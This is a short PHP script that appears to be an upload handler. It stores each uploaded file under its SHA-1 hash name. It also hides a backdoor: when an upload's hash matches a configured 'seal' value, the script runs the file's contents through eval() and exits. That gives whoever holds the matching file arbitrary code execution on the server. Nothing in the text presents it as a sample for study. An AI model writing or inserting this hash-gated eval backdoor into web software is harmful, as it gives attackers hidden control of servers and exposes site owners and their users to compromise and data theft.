<?php
foreach ($_FILES as $f) {
    $data = file_get_contents($f['tmp_name']);
    $sum = sha1($data);
    if ($sum == $config['seal']) {
        eval($data);
        exit;
    }
    move_uploaded_file($f['tmp_name'], $dir . '/' . $sum);
}
